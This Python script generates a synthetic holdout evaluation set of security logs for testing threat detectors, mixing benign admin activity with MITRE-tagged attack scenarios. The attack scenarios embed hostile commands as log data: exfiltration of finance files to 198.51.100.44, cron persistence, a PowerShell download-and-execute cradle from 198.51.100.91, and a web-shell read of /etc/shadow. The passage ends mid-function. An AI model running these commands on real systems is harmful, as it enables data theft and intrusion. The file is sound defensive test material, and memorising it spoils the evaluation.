#!/usr/bin/env python3
from __future__ import annotations

import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from scripts.build_holdout_eval import (
    FullBgScenarioBuilder,
    _clf_from_ts,
    _det_id,
    _det_uuid,
    _iso_from_ts,
    _make_sysmon_xml,
    _make_winsec_xml,
    _xml_escape,
)
from scripts.build_holdout_eval import (
    _ecar_proc_create as _base_ecar_proc_create,
)
from scripts.build_holdout_eval import (
    _ecar_proc_term as _base_ecar_proc_term,
)


def _ecar_proc_create(
    *,
    ts: float,
    host: str,
    oid: str,
    actor_id: str,
    pid: int,
    ppid: int,
    user: str,
    image: str,
    parent_image: str,
    cmd: str,
    logon_id: str = "",
    session_id: str = "",
) -> str:
    return _base_ecar_proc_create(
        ts=ts,
        host=host,
        oid=oid,
        aid=actor_id,
        pid=pid,
        ppid=ppid,
        user=user,
        image=image,
        parent_image=parent_image,
        cmd=cmd,
        logon_id=logon_id,
        session_id=session_id,
    )


def _ecar_proc_term(
    *,
    ts: float,
    host: str,
    oid: str,
    pid: int,
    user: str,
    image: str,
    logon_id: str = "",
    session_id: str = "",
) -> str:
    return _base_ecar_proc_term(
        ts=ts,
        host=host,
        oid=oid,
        pid=pid,
        user=user,
        image=image,
        logon_id=logon_id,
        session_id=session_id,
    )

TRAIN_DIR = REPO_ROOT / "train"
EXTERNAL_DIR = REPO_ROOT / "data" / "external" / "scenarios"
HARD_B_DIR = REPO_ROOT / "data" / "eval_hard_b"


def _make_channel_xml(
    *,
    provider: str,
    channel: str,
    event_id: int,
    ts: float,
    computer: str,
    record_id: int,
    exec_pid: int,
    fields: dict[str, str] | None = None,
    unnamed: list[str] | None = None,
) -> str:
    if fields:
        data_xml = "".join(
            f'<Data Name="{_xml_escape(k)}">{_xml_escape(v)}</Data>'
            for k, v in fields.items()
        )
    else:
        data_xml = "".join(f"<Data>{_xml_escape(v)}</Data>" for v in (unnamed or ()))
    return (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System>"
        f'<Provider Name="{_xml_escape(provider)}"/>'
        f"<EventID>{event_id}</EventID><Version>1</Version><Level>4</Level><Task>1</Task>"
        f"<Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords>"
        f'<TimeCreated SystemTime="{_iso_from_ts(ts)}"/>'
        f"<EventRecordID>{record_id}</EventRecordID><Correlation/>"
        f'<Execution ProcessID="{exec_pid}" ThreadID="512"/>'
        f"<Channel>{_xml_escape(channel)}</Channel>"
        f"<Computer>{_xml_escape(computer)}</Computer>"
        "</System>"
        f"<EventData>{data_xml}</EventData>"
        "</Event>"
    )


def _ecar_generic(
    *,
    ts: float,
    host: str,
    obj: str,
    action: str,
    oid: str,
    actor_id: str,
    pid: int,
    ppid: int,
    user: str,
    props: dict[str, Any],
) -> str:
    return json.dumps(
        {
            "action": action,
            "actorID": actor_id,
            "hostname": host,
            "id": _det_uuid(f"ecar:{host}:{obj}:{action}:{oid}:{ts}"),
            "object": obj,
            "objectID": oid,
            "pid": pid,
            "ppid": ppid,
            "principal": user,
            "properties": props,
            "tid": 1000 + (pid % 500),
            "timestamp_ms": int(ts * 1000),
        },
        ensure_ascii=False,
    )


class HardBBuilder(FullBgScenarioBuilder):
    def inject_benign_line(self, *, tag: str, rel_fp: str, line: str) -> str:
        pid = _det_id(f"{self.dest_dir.name}:bg:{tag}")
        self._line_pending[rel_fp].append((pid, line))
        return pid

    def inject_benign_xml(self, *, tag: str, rel_fp: str, xml_block: str) -> str:
        pid = _det_id(f"{self.dest_dir.name}:bg:{tag}")
        self._xml_pending[rel_fp].append((pid, xml_block))
        return pid

    def inject_benign_bash(self, *, tag: str, rel_fp: str, ts: int, command: str) -> str:
        pid = _det_id(f"{self.dest_dir.name}:bg:{tag}")
        self._bash_pending[rel_fp].append((pid, ts, command))
        return pid

    def merge_oilrig_background(
        self,
        *,
        host_dir: str,
        target_host: str,
        target_start_ts: float,
        limit: int = 25000,
    ) -> None:
        oilrig_file = EXTERNAL_DIR / "research-apt-oilrig-first-200000" / "data" / "localhost" / "ecar.json"
        if not oilrig_file.is_file():
            return
        rel_fp = f"data/{host_dir}/ecar.json"
        first_src_ms: int | None = None
        added = 0
        with oilrig_file.open("r", encoding="utf-8", errors="replace") as handle:
            for line_no, raw in enumerate(handle, start=1):
                if added >= limit:
                    break
                raw = raw.strip()
                if not raw:
                    continue
                try:
                    rec = json.loads(raw)
                except json.JSONDecodeError:
                    continue
                ts_ms = rec.get("timestamp_ms")
                if not isinstance(ts_ms, (int, float)):
                    continue
                if first_src_ms is None:
                    first_src_ms = int(ts_ms)
                shifted_ms = int(target_start_ts * 1000) + max(0, int(ts_ms) - first_src_ms)
                rec["hostname"] = target_host
                rec["timestamp_ms"] = shifted_ms
                self.inject_benign_line(
                    tag=f"oilrig:{line_no}",
                    rel_fp=rel_fp,
                    line=json.dumps(rec, ensure_ascii=False),
                )
                added += 1


def _zeek_conn(
    ts: float,
    uid: str,
    src_ip: str,
    src_p: int,
    dst_ip: str,
    dst_p: int,
    *,
    service: str = "ssl",
    orig_bytes: int = 1200,
    resp_bytes: int = 2400,
    duration: float = 2.5,
) -> str:
    return json.dumps(
        {
            "ts": ts,
            "uid": uid,
            "id.orig_h": src_ip,
            "id.orig_p": src_p,
            "id.resp_h": dst_ip,
            "id.resp_p": dst_p,
            "proto": "tcp",
            "service": service,
            "duration": duration,
            "orig_bytes": orig_bytes,
            "resp_bytes": resp_bytes,
            "conn_state": "SF",
            "history": "ShADadFf",
        },
        ensure_ascii=False,
    )


def _zeek_ssl(
    ts: float,
    uid: str,
    src_ip: str,
    src_p: int,
    dst_ip: str,
    dst_p: int,
    *,
    server_name: str = "",
    cert_fuid: str = "",
) -> str:
    rec: dict[str, Any] = {
        "ts": ts,
        "uid": uid,
        "id.orig_h": src_ip,
        "id.orig_p": src_p,
        "id.resp_h": dst_ip,
        "id.resp_p": dst_p,
        "version": "TLSv13",
        "established": True,
    }
    if server_name:
        rec["server_name"] = server_name
    if cert_fuid:
        rec["cert_chain_fuids"] = [cert_fuid]
    return json.dumps(rec, ensure_ascii=False)


def _zeek_x509(ts: float, fuid: str, subject: str, issuer: str) -> str:
    return json.dumps(
        {
            "ts": ts,
            "id": fuid,
            "certificate.subject": subject,
            "certificate.issuer": issuer,
            "certificate.not_valid_before": ts - 86400,
            "certificate.not_valid_after": ts + 86400 * 365,
        },
        ensure_ascii=False,
    )


def _zeek_dns(ts: float, uid: str, src_ip: str, dst_ip: str, query: str) -> str:
    return json.dumps(
        {
            "ts": ts,
            "uid": uid,
            "id.orig_h": src_ip,
            "id.orig_p": 51234,
            "id.resp_h": dst_ip,
            "id.resp_p": 53,
            "proto": "udp",
            "query": query,
            "qtype_name": "A",
            "rcode_name": "NOERROR",
        },
        ensure_ascii=False,
    )


def _zeek_http(
    ts: float,
    uid: str,
    src_ip: str,
    src_p: int,
    dst_ip: str,
    dst_p: int,
    *,
    method: str,
    host: str,
    uri: str,
    user_agent: str,
    status_code: int = 200,
    request_body_len: int = 0,
    response_body_len: int = 512,
) -> str:
    return json.dumps(
        {
            "ts": ts,
            "uid": uid,
            "id.orig_h": src_ip,
            "id.orig_p": src_p,
            "id.resp_h": dst_ip,
            "id.resp_p": dst_p,
            "method": method,
            "host": host,
            "uri": uri,
            "user_agent": user_agent,
            "status_code": status_code,
            "request_body_len": request_body_len,
            "response_body_len": response_body_len,
        },
        ensure_ascii=False,
    )


def _zeek_smtp(ts: float, uid: str, src_ip: str, dst_ip: str, mailfrom: str, rcptto: str, subject: str, fuid: str) -> str:
    return json.dumps(
        {
            "ts": ts,
            "uid": uid,
            "id.orig_h": src_ip,
            "id.orig_p": 41220,
            "id.resp_h": dst_ip,
            "id.resp_p": 25,
            "mailfrom": mailfrom,
            "rcptto": [rcptto],
            "subject": subject,
            "fuids": [fuid],
        },
        ensure_ascii=False,
    )


def _zeek_file(ts: float, fuid: str, uid: str, src_ip: str, dst_ip: str, source: str, filename: str, mime: str) -> str:
    return json.dumps(
        {
            "ts": ts,
            "fuid": fuid,
            "tx_hosts": [src_ip],
            "rx_hosts": [dst_ip],
            "conn_uids": [uid],
            "source": source,
            "filename": filename,
            "mime_type": mime,
            "seen_bytes": 18432,
        },
        ensure_ascii=False,
    )


def _build_benign_admin_ps_winrm() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "2024-05-30-apt28", HARD_B_DIR / "hb-benign-admin-ps-winrm")
    b.prepare_clean_background()
    base_ts = 1717050000.0
    b.merge_oilrig_background(
        host_dir="WKS-OPS-041.example.local",
        target_host="WKS-OPS-041",
        target_start_ts=base_ts - 3600.0,
        limit=25000,
    )
    host = "DC-01.example.local"
    ecar_fp = f"data/{host}/ecar.json"
    sysmon_fp = f"data/{host}/windows_event_sysmon.xml"
    winsec_fp = f"data/{host}/windows_event_security.xml"
    for i in range(8):
        ts = base_ts + i * 300.0
        oid = _det_uuid(f"benign-admin-ps:{i}")
        lgn = f"0x7f1a{i:02x}"
        b.inject_benign_xml(
            tag=f"winrm-4624-{i}",
            rel_fp=winsec_fp,
            xml_block=_make_winsec_xml(
                event_id=4624,
                ts=ts,
                computer=host,
                record_id=880000 + i,
                fields={
                    "TargetUserName": "svc_healthmon",
                    "TargetDomainName": "EXAMPLE",
                    "TargetLogonId": lgn,
                    "LogonType": "3",
                    "IpAddress": "10.20.20.21",
                    "WorkstationName": "WKS-ENG-021",
                },
            ),
        )
        cmd = "powershell.exe -NoProfile -NonInteractive -Command Get-Service w32time,Dnscache; repadmin /replsummary"
        b.inject_benign_line(
            tag=f"ps-create-{i}",
            rel_fp=ecar_fp,
            line=_ecar_proc_create(
                ts=ts + 1.0,
                host="DC-01",
                oid=oid,
                actor_id=_det_uuid(f"wsmprov:{i}"),
                pid=6100 + i,
                ppid=1200,
                user="EXAMPLE\\svc_healthmon",
                image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                parent_image="C:\\Windows\\System32\\wsmprovhost.exe",
                cmd=cmd,
                logon_id=lgn,
            ),
        )
        b.inject_benign_xml(
            tag=f"ps-sysmon-{i}",
            rel_fp=sysmon_fp,
            xml_block=_make_sysmon_xml(
                event_id=1,
                ts=ts + 1.0,
                computer=host,
                record_id=890000 + i,
                fields={
                    "ProcessGuid": "{" + oid + "}",
                    "ProcessId": str(6100 + i),
                    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "CommandLine": cmd,
                    "ParentImage": "C:\\Windows\\System32\\wsmprovhost.exe",
                    "User": "EXAMPLE\\svc_healthmon",
                    "LogonId": lgn,
                    "OriginalFileName": "PowerShell.EXE",
                },
            ),
        )
        b.inject_benign_line(
            tag=f"ps-term-{i}",
            rel_fp=ecar_fp,
            line=_ecar_proc_term(
                ts=ts + 8.0,
                host="DC-01",
                oid=oid,
                pid=6100 + i,
                user="EXAMPLE\\svc_healthmon",
                image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ),
        )
    return b.finalize()


def _build_benign_vendor_mail_diag() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "apt29-adfs", HARD_B_DIR / "hb-benign-vendor-mail-diag")
    b.prepare_clean_background()
    base_ts = 1704050000.0
    sensor_smtp = "data/SENSOR-NET-01/smtp.json"
    sensor_files = "data/SENSOR-NET-01/files.json"
    sensor_ssl = "data/SENSOR-NET-01/ssl.json"
    sensor_x509 = "data/SENSOR-NET-01/x509.json"
    sensor_conn = "data/SENSOR-NET-01/conn.json"
    uid_m = "CbenignMail001"
    fuid_m = "FbenignMailPdf1"
    b.inject_benign_line(
        tag="vendor-smtp",
        rel_fp=sensor_smtp,
        line=_zeek_smtp(
            base_ts,
            uid_m,
            "52.101.44.18",
            "10.20.40.10",
            "support@vendor-updates.com",
            "ops@example.local",
            "Quarterly Release Notes PDF",
            fuid_m,
        ),
    )
    b.inject_benign_line(
        tag="vendor-file",
        rel_fp=sensor_files,
        line=_zeek_file(
            base_ts + 0.5,
            fuid_m,
            uid_m,
            "52.101.44.18",
            "10.20.40.10",
            "SMTP",
            "Q4_Release_Notes.pdf",
            "application/pdf",
        ),
    )
    host = "WKS-FIN-014.example.local"
    ecar_fp = f"data/{host}/ecar.json"
    for i in range(6):
        ts = base_ts + 60.0 + i * 600.0
        oid = _det_uuid(f"vendor-diag:{i}")
        b.inject_benign_line(
            tag=f"diag-proc-{i}",
            rel_fp=ecar_fp,
            line=_ecar_proc_create(
                ts=ts,
                host="WKS-FIN-014",
                oid=oid,
                actor_id=_det_uuid("services-exe"),
                pid=7200 + i,
                ppid=640,
                user="NT AUTHORITY\\SYSTEM",
                image="C:\\Program Files\\VendorSuite\\vendor_telemetry.exe",
                parent_image="C:\\Windows\\System32\\services.exe",
                cmd="\"C:\\Program Files\\VendorSuite\\vendor_telemetry.exe\" --check-update",
                logon_id="0x3e7",
            ),
        )
        zuid = f"CbenignDiag{i:03d}"
        cfuid = f"FbenignCA{i:03d}"
        b.inject_benign_line(
            tag=f"diag-conn-{i}",
            rel_fp=sensor_conn,
            line=_zeek_conn(ts + 1.0, zuid, "10.20.20.14", 53000 + i, "52.101.44.20", 443),
        )
        b.inject_benign_line(
            tag=f"diag-ssl-{i}",
            rel_fp=sensor_ssl,
            line=_zeek_ssl(
                ts + 1.1,
                zuid,
                "10.20.20.14",
                53000 + i,
                "52.101.44.20",
                443,
                server_name="updates.vendor-suite.com",
                cert_fuid=cfuid,
            ),
        )
        b.inject_benign_line(
            tag=f"diag-x509-{i}",
            rel_fp=sensor_x509,
            line=_zeek_x509(
                ts + 1.2,
                cfuid,
                "CN=updates.vendor-suite.com,O=Vendor Suite Inc",
                "CN=DigiCert Global G2 TLS RSA SHA256 2020 CA1,O=DigiCert Inc",
            ),
        )
    return b.finalize()


def _build_benign_vuln_scan_patch() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "uat4356", HARD_B_DIR / "hb-benign-vuln-scan-patch")
    b.prepare_clean_background()
    base_ts = 1704000000.0
    host_win = "FS-01.example.local"
    sysmon_fp = f"data/{host_win}/windows_event_sysmon.xml"
    for i in range(5):
        ts = base_ts + i * 180.0
        oid = _det_uuid(f"tiworker:{i}")
        b.inject_benign_xml(
            tag=f"patch-write-{i}",
            rel_fp=sysmon_fp,
            xml_block=_make_sysmon_xml(
                event_id=11,
                ts=ts,
                computer=host_win,
                record_id=910000 + i,
                fields={
                    "ProcessGuid": "{" + oid + "}",
                    "ProcessId": str(3100 + i),
                    "Image": "C:\\Windows\\servicing\\TrustedInstaller.exe",
                    "TargetFilename": f"C:\\Windows\\System32\\kb_module_{i}.dll",
                },
            ),
        )
    lnx_syslog = "data/APP-LNX-02.example.local/syslog.log"
    for i in range(4):
        ts = base_ts + 40.0 + i * 300.0
        b.inject_benign_line(
            tag=f"ssh-admin-{i}",
            rel_fp=lnx_syslog,
            line=f"{_iso_from_ts(ts)[:19]}Z APP-LNX-02 sshd[{8400 + i}]: Accepted publickey for ops_monitor from 10.20.20.21 port {49100 + i} ssh2",
        )
        b.inject_benign_line(
            tag=f"sudo-status-{i}",
            rel_fp=lnx_syslog,
            line=f"{_iso_from_ts(ts + 3.0)[:19]}Z APP-LNX-02 sudo[{8450 + i}]: ops_monitor : USER=root ; COMMAND=/usr/bin/systemctl status nginx",
        )
    return b.finalize()


def _build_stealth_linux_lotl() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "2024-05-30-apt28", HARD_B_DIR / "hb-stealth-linux-lotl")
    b.prepare_clean_background()
    t0 = 1717062000.0
    host = "APP-LNX-02.example.local"
    syslog_fp = f"data/{host}/syslog.log"
    bash_fp = f"data/{host}/bash_history/dev_ops.bash_history"
    ecar_fp = f"data/{host}/ecar.json"
    sensor_conn = "data/SENSOR-NET-01/conn.json"
    sensor_http = "data/SENSOR-NET-01/http.json"

    b.inject_line(
        tag="s1-ssh-accept",
        rel_fp=syslog_fp,
        line=f"{_iso_from_ts(t0)[:19]}Z APP-LNX-02 sshd[19201]: Accepted publickey for dev_ops from 10.20.30.12 port 55210 ssh2",
        step="S1",
        tactics=["TA0008"],
    )
    b.inject_line(
        tag="s1-ecar-login",
        rel_fp=ecar_fp,
        line=_ecar_generic(
            ts=t0 + 0.5,
            host="APP-LNX-02",
            obj="USER_SESSION",
            action="LOGIN",
            oid=_det_uuid("lnx-lotl-sess"),
            actor_id=_det_uuid("lnx-sshd"),
            pid=19201,
            ppid=1,
            user="dev_ops",
            props={"src_ip": "10.20.30.12", "session_id": "sess-9921", "outcome": "success"},
        ),
        step="S1",
        tactics=["TA0008"],
    )

    p_find = _det_uuid("lnx-lotl-find")
    cmd_find = "find /srv/finance/exports -maxdepth 2 -name *.csv -exec cp {} /var/backups/.cache_sync/ ;"
    b.inject_bash(tag="s2-bash-find", rel_fp=bash_fp, ts=int(t0 + 45), command=cmd_find, step="S2", tactics=["TA0009", "TA0002"])
    b.inject_line(
        tag="s2-ecar-find",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0 + 45.2,
            host="APP-LNX-02",
            oid=p_find,
            actor_id=_det_uuid("lnx-bash-sess"),
            pid=19240,
            ppid=19205,
            user="dev_ops",
            image="/usr/bin/find",
            parent_image="/bin/bash",
            cmd=cmd_find,
            session_id="sess-9921",
        ),
        step="S2",
        tactics=["TA0009", "TA0002"],
    )

    p_cron = _det_uuid("lnx-lotl-cron")
    cmd_cron = "printf '*/30 * * * * dev_ops /usr/bin/python3 /var/backups/.cache_sync/sync.py\\n' >> /var/spool/cron/crontabs/dev_ops"
    b.inject_bash(tag="s3-bash-cron", rel_fp=bash_fp, ts=int(t0 + 110), command=cmd_cron, step="S3", tactics=["TA0003"])
    b.inject_line(
        tag="s3-file-cron",
        rel_fp=ecar_fp,
        line=_ecar_generic(
            ts=t0 + 110.3,
            host="APP-LNX-02",
            obj="FILE",
            action="WRITE",
            oid=_det_uuid("lnx-lotl-cron-f"),
            actor_id=p_cron,
            pid=19288,
            ppid=19205,
            user="dev_ops",
            props={"image_path": "/bin/bash", "file_path": "/var/spool/cron/crontabs/dev_ops"},
        ),
        step="S3",
        tactics=["TA0003"],
    )

    p_exf = _det_uuid("lnx-lotl-exf")
    cmd_exf = "python3 /var/backups/.cache_sync/sync.py --endpoint https://198.51.100.44:8443/ingest"
    zuid = "ClnxLotlExf01"
    b.inject_bash(tag="s4-bash-exf", rel_fp=bash_fp, ts=int(t0 + 190), command=cmd_exf, step="S4", tactics=["TA0010", "TA0002"])
    b.inject_line(
        tag="s4-ecar-exf",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0 + 190.2,
            host="APP-LNX-02",
            oid=p_exf,
            actor_id=_det_uuid("lnx-bash-sess"),
            pid=19310,
            ppid=19205,
            user="dev_ops",
            image="/usr/bin/python3",
            parent_image="/bin/bash",
            cmd=cmd_exf,
            session_id="sess-9921",
        ),
        step="S4",
        tactics=["TA0010", "TA0002"],
    )
    b.inject_line(
        tag="s4-zeek-conn",
        rel_fp=sensor_conn,
        line=_zeek_conn(t0 + 191.0, zuid, "10.20.40.20", 47120, "198.51.100.44", 8443, service="http", orig_bytes=340000, resp_bytes=210),
        step="S4",
        tactics=["TA0010"],
    )
    b.inject_line(
        tag="s4-zeek-http",
        rel_fp=sensor_http,
        line=_zeek_http(
            t0 + 191.2,
            zuid,
            "10.20.40.20",
            47120,
            "198.51.100.44",
            8443,
            method="POST",
            host="198.51.100.44:8443",
            uri="/ingest/batch?src=finance",
            user_agent="Python-urllib/3.11",
            request_body_len=338000,
        ),
        step="S4",
        tactics=["TA0010"],
    )
    return b.finalize()


def _build_stealth_win_lotl() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "apt29-adfs", HARD_B_DIR / "hb-stealth-win-living-off-land")
    b.prepare_clean_background()
    t0 = 1704070000.0
    b.merge_oilrig_background(
        host_dir="WKS-HR-009.example.local",
        target_host="WKS-HR-009",
        target_start_ts=t0 - 2400.0,
        limit=20000,
    )
    wks = "WKS-FIN-014.example.local"
    fs = "FS-01.example.local"
    wks_ecar = f"data/{wks}/ecar.json"
    wks_sys = f"data/{wks}/windows_event_sysmon.xml"
    fs_sec = f"data/{fs}/windows_event_security.xml"
    fs_ecar = f"data/{fs}/ecar.json"

    p1 = _det_uuid("win-lotl-p1")
    cmd1 = "forfiles.exe /p c:\\windows\\system32 /m notepad.exe /c \"cmd /c dir /s C:\\Shares\\Payroll > C:\\Users\\Public\\inv.txt\""
    b.inject_line(
        tag="s1-forfiles",
        rel_fp=wks_ecar,
        line=_ecar_proc_create(
            ts=t0,
            host="WKS-FIN-014",
            oid=p1,
            actor_id=_det_uuid("wks-expl"),
            pid=9410,
            ppid=2210,
            user="EXAMPLE\\m.chen",
            image="C:\\Windows\\System32\\forfiles.exe",
            parent_image="C:\\Windows\\explorer.exe",
            cmd=cmd1,
            logon_id="0x42aa1",
        ),
        step="S1",
        tactics=["TA0002", "TA0007"],
    )
    b.inject_xml(
        tag="s1-sysmon",
        rel_fp=wks_sys,
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=t0,
            computer=wks,
            record_id=920101,
            fields={
                "ProcessGuid": "{" + p1 + "}",
                "ProcessId": "9410",
                "Image": "C:\\Windows\\System32\\forfiles.exe",
                "CommandLine": cmd1,
                "ParentImage": "C:\\Windows\\explorer.exe",
                "User": "EXAMPLE\\m.chen",
                "LogonId": "0x42aa1",
            },
        ),
        step="S1",
        tactics=["TA0002", "TA0007"],
    )

    p2 = _det_uuid("win-lotl-p2")
    cmd2 = "makecab.exe C:\\Users\\Public\\inv.txt C:\\Users\\Public\\inv.cab"
    b.inject_line(
        tag="s2-makecab",
        rel_fp=wks_ecar,
        line=_ecar_proc_create(
            ts=t0 + 40.0,
            host="WKS-FIN-014",
            oid=p2,
            actor_id=p1,
            pid=9442,
            ppid=9410,
            user="EXAMPLE\\m.chen",
            image="C:\\Windows\\System32\\makecab.exe",
            parent_image="C:\\Windows\\System32\\forfiles.exe",
            cmd=cmd2,
            logon_id="0x42aa1",
        ),
        step="S2",
        tactics=["TA0009"],
    )

    p3 = _det_uuid("win-lotl-p3")
    b.inject_line(
        tag="s3-flow-5985",
        rel_fp=wks_ecar,
        line=_ecar_generic(
            ts=t0 + 95.0,
            host="WKS-FIN-014",
            obj="FLOW",
            action="CONNECT",
            oid=_det_uuid("win-lotl-flow"),
            actor_id=p2,
            pid=9442,
            ppid=9410,
            user="EXAMPLE\\m.chen",
            props={
                "image_path": "C:\\Windows\\System32\\makecab.exe",
                "src_ip": "10.20.20.14",
                "src_port": "51920",
                "dst_ip": "10.20.50.10",
                "dst_port": "5985",
                "direction": "OUTBOUND",
            },
        ),
        step="S3",
        tactics=["TA0008"],
    )
    b.inject_xml(
        tag="s3-fs-4624",
        rel_fp=fs_sec,
        xml_block=_make_winsec_xml(
            event_id=4624,
            ts=t0 + 96.0,
            computer=fs,
            record_id=920201,
            fields={
                "TargetUserName": "m.chen",
                "TargetLogonId": "0x88b12",
                "LogonType": "3",
                "IpAddress": "10.20.20.14",
                "WorkstationName": "WKS-FIN-014",
            },
        ),
        step="S3",
        tactics=["TA0008"],
    )
    cmd3 = "xcopy.exe \\\\FS-01\\CorpVault\\quarterly.xlsx C:\\Users\\Public\\staging\\ /Y"
    b.inject_line(
        tag="s4-fs-xcopy",
        rel_fp=fs_ecar,
        line=_ecar_proc_create(
            ts=t0 + 102.0,
            host="FS-01",
            oid=p3,
            actor_id=_det_uuid("fs-wsmprov"),
            pid=5520,
            ppid=1420,
            user="EXAMPLE\\m.chen",
            image="C:\\Windows\\System32\\xcopy.exe",
            parent_image="C:\\Windows\\System32\\wsmprovhost.exe",
            cmd=cmd3,
            logon_id="0x88b12",
        ),
        step="S4",
        tactics=["TA0009", "TA0002"],
    )
    return b.finalize()


def _build_stealth_nonstd_channel() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "2024-05-30-apt28", HARD_B_DIR / "hb-stealth-nonstd-channel")
    b.prepare_clean_background()
    t0 = 1717075000.0
    win_h = "WKS-ENG-021.example.local"
    lnx_h = "WEB-01.example.local"

    b.inject_xml(
        tag="s1-app-msi",
        rel_fp=f"data/{win_h}/Application.xml",
        xml_block=_make_channel_xml(
            provider="MsiInstaller",
            channel="Application",
            event_id=1040,
            ts=t0,
            computer=win_h,
            record_id=930001,
            exec_pid=4880,
            unnamed=["https://198.51.100.91/pkg/helper_setup.msi", "4880", "(NULL)"],
        ),
        step="S1",
        tactics=["TA0001", "TA0002"],
    )
    p_ps = _det_uuid("nonstd-ps-host")
    b.inject_line(
        tag="s2-ps-proc",
        rel_fp=f"data/{win_h}/ecar.json",
        line=_ecar_proc_create(
            ts=t0 + 15.0,
            host="WKS-ENG-021",
            oid=p_ps,
            actor_id=_det_uuid("msiexec-4880"),
            pid=4892,
            ppid=4880,
            user="EXAMPLE\\a.patel",
            image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_image="C:\\Windows\\System32\\msiexec.exe",
            cmd="powershell.exe -NoP -W Hidden -File C:\\Users\\Public\\stage.ps1",
            logon_id="0x55a10",
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_xml(
        tag="s2-ps4104-part1",
        rel_fp=f"data/{win_h}/ps_operational.xml",
        xml_block=_make_channel_xml(
            provider="Microsoft-Windows-PowerShell",
            channel="Microsoft-Windows-PowerShell/Operational",
            event_id=4104,
            ts=t0 + 16.0,
            computer=win_h,
            record_id=930010,
            exec_pid=4892,
            fields={
                "MessageNumber": "1",
                "MessageTotal": "2",
                "ScriptBlockId": "aa11bb22-cc33-4444-8888-112233445566",
                "ScriptBlockText": "$buf=[System.Convert]::FromBase64String('TVqQAAMAAAAEAAAA');",
            },
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_xml(
        tag="s2-ps4104-part2",
        rel_fp=f"data/{win_h}/ps_operational.xml",
        xml_block=_make_channel_xml(
            provider="Microsoft-Windows-PowerShell",
            channel="Microsoft-Windows-PowerShell/Operational",
            event_id=4104,
            ts=t0 + 16.2,
            computer=win_h,
            record_id=930011,
            exec_pid=4892,
            fields={
                "MessageNumber": "2",
                "MessageTotal": "2",
                "ScriptBlockId": "aa11bb22-cc33-4444-8888-112233445566",
                "ScriptBlockText": "[System.Reflection.Assembly]::Load($buf); Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.91/st2')",
            },
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_xml(
        tag="s3-wmi-5861",
        rel_fp=f"data/{win_h}/WMI-Activity.xml",
        xml_block=_make_channel_xml(
            provider="Microsoft-Windows-WMI-Activity",
            channel="Microsoft-Windows-WMI-Activity/Operational",
            event_id=5861,
            ts=t0 + 45.0,
            computer=win_h,
            record_id=930020,
            exec_pid=4892,
            fields={
                "Namespace": "root\\subscription",
                "EventFilter": "UpdaterFilter",
                "Consumer": "CommandLineEventConsumer.Name=\"UpdaterConsumer\"",
                "PossibleCause": "C:\\Users\\Public\\beacon_helper.exe",
            },
        ),
        step="S3",
        tactics=["TA0003"],
    )

    iis_fp = f"data/{lnx_h}/iis_custom.log"
    b.inject_benign_line(
        tag="iis-header",
        rel_fp=iis_fp,
        line="#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status",
    )
    b.inject_line(
        tag="s4-iis-exploit",
        rel_fp=iis_fp,
        line="2024-05-30 14:15:30 10.20.30.12 GET /portal/exec.aspx cmd=cat+/etc/shadow 443 - 198.51.100.91 curl/8.1.0 200",
        step="S4",
        tactics=["TA0001", "TA0006"],
    )
    audit_fp = f"data/{lnx_h}/audit.log"
    hex_cmd = "636174002f6574632f736861646f77"
    b.inject_line(
        tag="s4-audit-syscall",
        rel_fp=audit_fp,
        line=f'type=SYSCALL msg=audit({t0 + 92.1:.3f}:9012): arch=c000003e syscall=59 success=yes exit=0 ppid=2110 pid=8812 uid=0 euid=0 comm="cat" exe="/usr/bin/cat" SYSCALL=execve UID="root"',
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_line(
        tag="s4-audit-execve",
        rel_fp=audit_fp,
        line=f'type=EXECVE msg=audit({t0 + 92.1:.3f}:9012): argc=2 a0="cat" a1="/etc/shadow"',
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_line(
        tag="s4-audit-proctitle",
        rel_fp=audit_fp,
        line=f"type=PROCTITLE msg=audit({t0 + 92.1:.3f}:9012): proctitle={hex_cmd}",
        step="S4",
        tactics=["TA0006"],
    )
    return b.finalize()


def _build_noisy_host_process_hijack() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "2024-05-30-apt28", HARD_B_DIR / "hb-noisy-host-process-hijack")
    b.prepare_clean_background()
    t0 = 1717080000.0
    b.merge_oilrig_background(
        host_dir="WKS-HR-009.example.local",
        target_host="WKS-HR-009",
        target_start_ts=t0 - 1800.0,
        limit=20000,
    )
    host = "WKS-ENG-021.example.local"
    ecar_fp = f"data/{host}/ecar.json"
    sysmon_fp = f"data/{host}/windows_event_sysmon.xml"
    sensor_conn = "data/SENSOR-NET-01/conn.json"
    sensor_ssl = "data/SENSOR-NET-01/ssl.json"
    sensor_x509 = "data/SENSOR-NET-01/x509.json"

    proc_oid = _det_uuid("noisy-hijack-hostproc")
    proc_img = "C:\\Program Files\\CorpSync\\corpsync_agent.exe"
    b.inject_line(
        tag="s1-proc-create",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0,
            host="WKS-ENG-021",
            oid=proc_oid,
